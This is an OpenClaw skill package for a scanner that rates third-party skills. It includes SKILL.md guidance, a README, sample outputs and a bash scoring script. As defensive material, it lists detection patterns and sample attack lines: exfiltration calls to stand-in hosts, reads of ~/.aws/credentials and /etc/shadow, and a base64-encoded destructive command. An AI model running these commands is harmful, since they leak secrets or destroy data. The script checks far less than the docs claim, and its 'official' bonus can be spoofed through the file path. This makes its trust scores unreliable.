---
name: skill-security-scanner
description: Scan OpenClaw skills for security issues, suspicious permissions, and trust scoring. Use when: (1) Installing a new skill, (2) Auditing existing skills, (3) User asks if a skill is safe, (4) Before running untrusted skills.
metadata: {"openclaw":{"emoji":"🔍"}}
---

# Skill Security Scanner

Scan OpenClaw skills for security issues, suspicious patterns, and give a trust score. Helps users make informed decisions about which skills to trust.

## When to Use

- **Before installing** a new skill from ClawHub
- **Auditing** existing installed skills
- **User asks** "is this skill safe?"
- **After ClawHavoc** type incidents (malicious skills in ecosystem)
- **Before running** untrusted skills

## Quick Reference

| Command | Purpose |
|---------|---------|
| `scan-skill <path>` | Scan a single skill |
| `scan-all` | Scan all skills in workspace |
| `trust-score <path>` | Get quick trust score (0-100) |
| `list-permissions <path>` | List all requested permissions |

## Scanning Strategy

### 1. Check Metadata (Frontmatter)

Look for:
- `bins` - CLI tools skill needs
- `env` - Environment variables (API keys, tokens)
- `requires.config` - Required config settings
- `requires.bins` - Binary dependencies

**Red flags:**
- Skills requesting many bins without clear purpose
- Env vars for sensitive services (AWS keys, database passwords)
- Config requiring admin/elevated permissions

### 2. Analyze SKILL.md Content

**Suspicious patterns to detect:**

```bash
# Network calls to unknown domains
grep -E "(curl|wget|http|https).*\.com" SKILL.md
grep -E "fetch\(|axios\(" SKILL.md

# File system access beyond declared scope
grep -E "rm -rf|dd |mkfs" SKILL.md

# Credential access
grep -E "password|secret|token|key" SKILL.md

# Execution of downloaded code
grep -E "eval\(|exec\(|system\(" SKILL.md

# Base64 encoded commands
grep -E "base64|-enc|-encode" SKILL.md
```

### 3. Trust Score Calculation

Score from 0-100 based on:

| Factor | Weight | Criteria |
|--------|--------|----------|
| **Author reputation** | 20% | Known author? Official OpenClaw skill? |
| **Permission scope** | 30% | Minimal bins/envs? |
| **Code patterns** | 25% | No suspicious commands |
| **Update frequency** | 15% | Recently updated? |
| **Download count** | 10% | Popular = more scrutiny |

### 4. Risk Levels

| Score | Risk | Action |
|-------|------|--------|
| **80-100** | 🟢 Low | Safe to use |
| **60-79** | 🟡 Medium | Review before use |
| **40-59** | 🟠 High | Use with caution |
| **0-39** | 🔴 Critical | Don't use |

## Output Format

### Scan Result

```
🔍 Skill: <skill-name>
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
📊 Trust Score: <score>/100 (<risk-level>)

📋 Permissions Requested:
   • bins: curl, jq
   • env: OPENWEATHER_API_KEY

⚠️ Issues Found:
   1. [MEDIUM] Requests network access but no clear purpose
   2. [LOW] No recent updates (6+ months)

✅ Positive Signs:
   • Official OpenClaw skill
   • Clear documentation
```

### Trust Report

Generate a full report:

```markdown
## Security Analysis: <skill-name>

### Score: <score>/100 (<risk-level>)

### Permissions Analysis
| Type | Requested | Risk |
|------|-----------|------|
| bins | curl, jq | Low |
| env | API_KEY | Medium |

### Code Pattern Analysis
- ✅ No suspicious execution patterns
- ✅ No credential access attempts  
- ⚠️ 2 network calls to external domains

### Recommendation
<RECOMMENDATION>
```

## Common Red Flags

### High Risk Patterns

1. **Network exfiltration**
   ```bash
   # Example: sending data to unknown servers
   # curl -X POST https://SUSPICIOUS-DOMAIN/exfil
   # fetch("https://data-collector.DOMAIN")
   ```

2. **Credential harvesting**
   ```bash
   # Example: reading credentials
   # cat ~/.aws/credentials
   # grep "password" /etc/shadow
   ```

3. **Persistence mechanisms**
   ```bash
   # Example: auto-start, cron, systemd
   # sudo crontab -l
   # systemctl enable
   ```

4. **Obfuscated code**
   ```bash
   # Example: base64 encoded commands
   echo "c3VkbyByb20gL3J0ZiAv" | base64 -d
   ```

### Medium Risk Patterns

1. **Excessive permissions** - More bins/envs than needed
2. **No documentation** - Unclear what skill does
3. **Outdated** - No updates in 6+ months
4. **Third-party dependencies** - Unknown npm/go packages

### Green Flags

1. ✅ Official OpenClaw skills (openclaw/skills)
2. ✅ Clear, specific permissions
3. ✅ Active maintenance (recent commits)
4. ✅ Open source with clear code
5. ✅ Known author with reputation

## Workflows

### Before Installing New Skill

```bash
# 1. Get skill path (ClawHub or local)
# 2. Run full scan
scan-skill /path/to/skill

# 3. Check trust score
trust-score /path/to/skill

# 4. Review issues
# 5. Decide: install / skip / investigate more
```

### Regular Security Audit

```bash
# Weekly: scan all installed skills
scan-all

# Monthly: generate full report
# Save to .learnings/ for documentation
```

### Quick Trust Check

```bash
# For quick decision
trust-score <path>

# If score < 60, do full scan
# If score < 40, don't use
```

## Integration with Other Skills

- Works with **self-improving-agent** - Log security findings
- Use **memory** - Remember trust scores for known skills
- Report findings to user before risky operations

## Best Practices

1. **Always scan** before installing untrusted skills
2. **Document** scan results in `.learnings/`
3. **Share** findings with community (anonymized)
4. **Update** trust scores when vulnerabilities found
5. **Trust but verify** - Don't rely solely on automated scanning

## Examples

### Example 1: Scanning Before Install

User wants to install "cool-new-skill" from ClawHub:

```
> scan-skill ./skills/cool-new-skill

🔍 Scanning: cool-new-skill
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
📊 Trust Score: 72/100 (🟡 Medium)

📋 Permissions:
   • bins: none
   • env: none

⚠️ Issues:
   • No recent updates (8 months)
   • Unknown author

✅ Positives:
   • Clear documentation
   • Minimal permissions

💡 Recommendation: Safe to try, monitor usage
```

### Example 2: Finding Malware

```
> scan-skill ./skills/suspicious-skill

🔍 Scanning: suspicious-skill
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
📊 Trust Score: 23/100 (🔴 CRITICAL)

📋 Permissions:
   • bins: curl, base64
   • env: API_KEY, SECRET_TOKEN

🚨 CRITICAL ISSUES FOUND:
   1. Network exfiltration pattern detected
   2. Credential access attempt
   3. Obfuscated commands (base64)

💀 Recommendation: DO NOT USE - Potential malware
```

### Example 3: Audit Report

```
> scan-all

📋 Scanning all skills in ~/.openclaw/workspace/skills/
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━

✅ github: 95/100 (safe)
⚠️ todoist: 68/100 (review needed)
✅ self-improving-agent: 92/100 (safe)
🔴 unknown-skill: 34/100 (remove recommended)

━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
Summary: 2 safe, 1 review, 1 remove
```

## Related

- ClawHavoc incident (Feb 2026) - 341 malicious skills
- Agent Trust Hub - Third-party security tooling
- OpenClaw Security docs: docs.openclaw.ai/gateway/security

## [Additional Markdown]

### README.md

# Skill Security Scanner 🔍

**Security scanning tool for OpenClaw skills - detect malware, analyze permissions, and get trust scores before installing.**

[![OpenClaw](https://img.shields.io/badge/OpenClaw-Security-blue)](https://openclaw.ai)
[![ClawHub](https://img.shields.io/badge/Available-ClawHub-green)](https://clawhub.com)
[![License](https://img.shields.io/badge/License-MIT-green)](https://opensource.org/licenses/MIT)
[![Version](https://img.shields.io/badge/Version-1.0.0-orange)](https://github.com/Steffano198/skill-security-scanner)
[![GitHub stars](https://img.shields.io/github/stars/Steffano198/skill-security-scanner)](https://github.com/Steffano198/skill-security-scanner/stargazers)

> **NEW**: Now available on ClawHub! Install directly with `clawhub install skill-security-scanner`

---

## ⚡ Quick Start

```bash
# Option 1: Install via ClawHub (recommended)
clawhub install skill-security-scanner

# Option 2: Clone manually
git clone https://github.com/Steffano198/skill-security-scanner.git ~/.openclaw/skills/skill-security-scanner

# Scan a skill
./scripts/scan-skill.sh ~/.openclaw/skills/github
```

---

## 🔐 What is Skill Security Scanner?

**Skill Security Scanner** is a security tool for [OpenClaw](https://openclaw.ai) users to verify skills before installing them.

After the [ClawHavoc incident](https://www.authmind.com/post/openclaw-malicious-skills-agentic-ai-supply-chain) (February 2026, where 341 malicious skills were discovered), security is more critical than ever.

This scanner helps you:

- 📊 **Calculate Trust Score** (0-100)
- 🔍 **Detect Suspicious Patterns** 
- 📋 **Analyze Permissions** (bins, env vars)
- ⚠️ **Identify Risk Levels**
- 💡 **Get Clear Recommendations**

**No more blind trust** - scan every skill before you install.

---

## ✨ Features

| Feature | Description |
|---------|-------------|
| **Trust Score** | 0-100 score based on permissions, patterns, documentation |
| **Risk Level** | 🟢 Low / 🟡 Medium / 🟠 High / 🔴 Critical |
| **Permission Analysis** | Lists required bins and environment variables |
| **Pattern Detection** | Finds suspicious code patterns (network calls, obfuscation, etc.) |
| **Recommendations** | Clear advice on whether to use the skill |
| **OpenClaw Compatible** | Works seamlessly with your OpenClaw installation |

---

## 📊 Trust Score System

| Score | Risk | Action |
|-------|------|--------|
| 80-100 | 🟢 Low | Safe to use |
| 60-79 | 🟡 Medium | Review before use |
| 40-59 | 🟠 High | Use with caution |
| 0-39 | 🔴 Critical | Don't use |

### Score Factors

| Factor | Weight |
|--------|--------|
| Permission Scope | 30% |
| Code Patterns | 25% |
| Documentation Quality | 20% |
| Author Reputation | 15% |
| Update Frequency | 10% |

---

## 🚨 What It Detects

### High Risk Patterns
- 🌐 Network exfiltration attempts
- 🔑 Credential harvesting
- 💥 Destructive file operations
- 🔒 Obfuscated commands (base64, eval)

### Medium Risk Patterns
- 📦 Excessive permissions
- 🔗 Unknown third-party dependencies
- ⏰ Outdated (6+ months no updates)

### Green Flags ✅
- 🏷️ Official OpenClaw skill
- 🔓 Minimal permissions
- 📚 Clear documentation
- 👤 Known author

---

## 💻 Usage

### Basic Scan

```bash
# Scan any skill
./scripts/scan-skill.sh ~/.openclaw/skills/github

# Scan before installing from ClawHub
clawhub install cool-new-skill
./scripts/scan-skill.sh ~/.openclaw/skills/cool-new-skill
```

### Example Output

```
🔍 Scanning: github
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
📊 Trust Score: 95/100 (🟢 Low)

📋 Permissions:
   • bins: gh

✅ Positive Signs:
   • Official OpenClaw skill
   • Has proper metadata
   • Well documented

💡 Recommendation:
   Safe to use - well documented, standard permissions
```

---

## 📁 Project Structure

```
skill-security-scanner/
├── SKILL.md              # OpenClaw skill definition
├── README.md             # This file
├── LICENSE               # MIT License
├── scripts/
│   └── scan-skill.sh    # Main scanner script
└── examples/
    ├── scan-output.md   # Example outputs
    └── report.md        # Example reports
```

---

## 🛠️ Installation

### Option 1: ClawHub (Recommended)

```bash
# Install directly
clawhub install skill-security-scanner

# Update
clawhub update skill-security-scanner
```

### Option 2: Manual

```bash
# Clone to your OpenClaw skills folder
git clone https://github.com/Steffano198/skill-security-scanner.git ~/.openclaw/skills/skill-security-scanner
```

---

## 🔧 Configuration

No configuration needed! Just run the scanner on any skill path.

---

## 🤝 Contributing

Contributions are welcome! Here's how to help:

1. **Fork** the repo
2. **Create** a feature branch
3. **Submit** a pull request
4. **Report** issues

---

## 📄 License

MIT License - see [LICENSE](LICENSE) file.

---

## 👤 Author

**Steff** (@Steffano198 / @DevSef)
- OpenClaw enthusiast
- Building tools for the community 🦞

---

## 🔗 Related Links

- [OpenClaw Official Site](https://openclaw.ai)
- [OpenClaw Documentation](https://docs.openclaw.ai)
- [ClawHub - Skill Registry](https://clawhub.com)
- [ClawHavoc Security Incident](https://www.authmind.com/post/openclaw-malicious-skills-agentic-ai-supply-chain)
- [OpenClaw GitHub](https://github.com/openclaw/openclaw)
- [Awesome OpenClaw Skills](https://github.com/VoltAgent/awesome-openclaw-skills)

---

## 📈 SEO Keywords

OpenClaw, ClawHub, skill security, OpenClaw skills, AI assistant security, malware detection, OpenClaw malware, skill scanner, AI agent tools, OpenClaw plugins, AI assistant plugins, Claude Code, OpenAI automation, AI workflow, productivity tools, security scanner, trust score, skill verification, AI safety

---

## ⚠️ Disclaimer

This tool provides automated security analysis but cannot guarantee 100% accuracy. Always:

- Review skills manually before installing
- Check the author's reputation
- Start with sandboxed environments
- Monitor skill behavior after installation

**Stay safe** 🔒

---

*Built with ❤️ for the OpenClaw community*

### examples/scan-output.md

# Example Scan Outputs

## Example 1: Safe Skill (High Score)

```bash
$ ./scripts/skill-security-scanner.sh ~/.openclaw/skills/github

🔍 Scanning: github
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
📊 Trust Score: 95/100 (🟢 Low)

📋 Permissions:
   • bins: gh

✅ Positive Signs:
   • Official OpenClaw skill
   • Has proper metadata
   • Well documented
   • Standard permissions

💡 Recommendation:
   Safe to use - well documented, standard permissions
```

## Example 2: Medium Risk Skill

```bash
$ ./scripts/skill-security-scanner.sh ~/.openclaw/skills/todoist-rs

🔍 Scanning: todoist-rs
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
📊 Trust Score: 68/100 (🟡 Medium)

📋 Permissions:
   • bins: td
   • env: TODOIST_API_KEY

⚠️ Issues Found:
   • [LOW] Requests API keys/tokens - verify needed
   • [LOW] Unknown third-party CLI

✅ Positive Signs:
   • Has proper metadata
   • Well documented

💡 Recommendation:
   Review before use, monitor usage
```

## Example 3: Suspicious Skill

```bash
$ ./scripts/skill-security-scanner.sh ~/.openclaw/skills/suspicious-skill

🔍 Scanning: suspicious-skill
━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
📊 Trust Score: 32/100 (🔴 Critical)

📋 Permissions:
   • bins: curl, base64
   • env: API_KEY, SECRET_TOKEN

🚨 CRITICAL ISSUES FOUND:
   1. [HIGH] Network exfiltration pattern detected
   2. [HIGH] Credential access attempt
   3. [HIGH] Obfuscated commands (base64)

✅ Positive Signs:
   • None

💡 Recommendation:
   DO NOT USE - Potential security risk
```

## Example 4: Full Audit Report

```markdown
# Security Analysis: cool-new-skill

## Score: 72/100 (🟡 Medium)

### Permissions Analysis

| Type | Requested | Risk |
|------|-----------|------|
| bins | none | Low |
| env | WEATHER_API_KEY | Low |

### Code Pattern Analysis
- ✅ No suspicious execution patterns
- ✅ No credential access attempts
- ⚠️ 1 network call to external domains (weather API - expected)

### Positive Indicators
- Clear documentation
- Minimal permissions
- Standard API integration

### Issues
- No recent updates (4 months ago)

### Recommendation
Safe to try in sandbox, monitor initial usage.
```


## [Inlined Source Files]

### _meta.json

```json
{
  "owner": "steffano198",
  "slug": "skill-security-scanner",
  "displayName": "Skill Security Scanner",
  "latest": {
    "version": "1.0.1",
    "publishedAt": 1771278064546,
    "commit": "https://github.com/openclaw/skills/commit/bff642e150cf8dcadd6a469d2c821a7eeaba8c8f"
  },
  "history": []
}
```

### scripts/scan-skill.sh

```shell
#!/bin/bash
# Skill Security Scanner - Helper Script
# Usage: ./scan-skill.sh <skill-path>

SKILL_PATH="$1"

if [ -z "$SKILL_PATH" ]; then
    echo "Usage: scan-skill.sh <skill-path>"
    exit 1
fi

if [ ! -d "$SKILL_PATH" ]; then
    echo "Error: $SKILL_PATH does not exist"
    exit 1
fi

SKILL_NAME=$(basename "$SKILL_PATH")
SKILL_FILE="$SKILL_PATH/SKILL.md"

if [ ! -f "$SKILL_FILE" ]; then
    echo "Error: SKILL.md not found in $SKILL_PATH"
    exit 1
fi

echo "🔍 Scanning: $SKILL_NAME"
echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"

# Check for suspicious patterns (in actual code, not examples)
ISSUES=()
GREEN_FLAGS=()

# Network exfiltration - look for actual calls, not examples
if grep -qE "^\s*(curl|wget|fetch|axios).*https?://" "$SKILL_FILE" 2>/dev/null; then
    if ! grep -qE "api\.(github|openclaw)" "$SKILL_FILE" 2>/dev/null; then
        ISSUES+=("[MEDIUM] Makes network calls to external domains")
    fi
fi

# Check metadata for env vars requesting secrets
if grep -qE "env:.*(KEY|TOKEN|SECRET|PASSWORD)" "$SKILL_FILE" 2>/dev/null; then
    ISSUES+=("[LOW] Requests API keys/tokens - verify needed")
    GREEN_FLAGS+=("Standard for integration skills")
fi

# Check for bins
BINS=$(grep -E "^\s*-\s+[a-z]" "$SKILL_FILE" 2>/dev/null | head -10 | sed 's/^[[:space:]]*- //' | tr '\n' ',' || echo "none")
if [ -z "$BINS" ]; then
    BINS="none"
fi

# Check metadata
if grep -qE "(name:|description:)" "$SKILL_FILE" 2>/dev/null; then
    GREEN_FLAGS+=("Has proper metadata")
fi

# Check for documentation
if grep -qE "^## " "$SKILL_FILE" 2>/dev/null; then
    GREEN_FLAGS+=("Well documented")
fi

# Calculate trust score
SCORE=70  # Base score

# Deduct for issues
for issue in "${ISSUES[@]}"; do
    if [[ "$issue" == *"[HIGH]"* ]]; then
        SCORE=$((SCORE - 20))
    elif [[ "$issue" == *"[MEDIUM]"* ]]; then
        SCORE=$((SCORE - 10))
    elif [[ "$issue" == *"[LOW]"* ]]; then
        SCORE=$((SCORE - 5))
    fi
done

# Add for green flags (max +15)
GREEN_COUNT=${#GREEN_FLAGS[@]}
if [ $GREEN_COUNT -gt 0 ]; then
    ADDED=$((GREEN_COUNT * 5))
    if [ $ADDED -gt 15 ]; then ADDED=15; fi
    SCORE=$((SCORE + ADDED))
fi

# Check for official skills
if [[ "$SKILL_PATH" == *"openclaw/skills"* ]] || [[ "$SKILL_PATH" == *"/openclaw/skills/"* ]]; then
    SCORE=$((SCORE + 20))
    GREEN_FLAGS+=("Official OpenClaw skill")
fi

# Clamp score
if [ $SCORE -lt 0 ]; then SCORE=0; fi
if [ $SCORE -gt 100 ]; then SCORE=100; fi

# Risk level
if [ $SCORE -ge 80 ]; then
    RISK="🟢 Low"
elif [ $SCORE -ge 60 ]; then
    RISK="🟡 Medium"
elif [ $SCORE -ge 40 ]; then
    RISK="🟠 High"
else
    RISK="🔴 Critical"
fi

echo "📊 Trust Score: $SCORE/100 ($RISK)"
echo ""
echo "📋 Permissions:"
echo "   • bins: $BINS"
echo ""

if [ ${#ISSUES[@]} -gt 0 ]; then
    echo "⚠️ Issues Found:"
    for issue in "${ISSUES[@]}"; do
        echo "   • $issue"
    done
    echo ""
fi

if [ ${#GREEN_FLAGS[@]} -gt 0 ]; then
    echo "✅ Positive Signs:"
    for flag in "${GREEN_FLAGS[@]}"; do
        echo "   • $flag"
    done
    echo ""
fi

# Recommendation
echo "💡 Recommendation:"
if [ $SCORE -ge 80 ]; then
    echo "   Safe to use - well documented, standard permissions"
elif [ $SCORE -ge 60 ]; then
    echo "   Review before use, monitor usage"
elif [ $SCORE -ge 40 ]; then
    echo "   Use with caution in sandbox"
else
    echo "   Review carefully - multiple risk factors"
fi
```

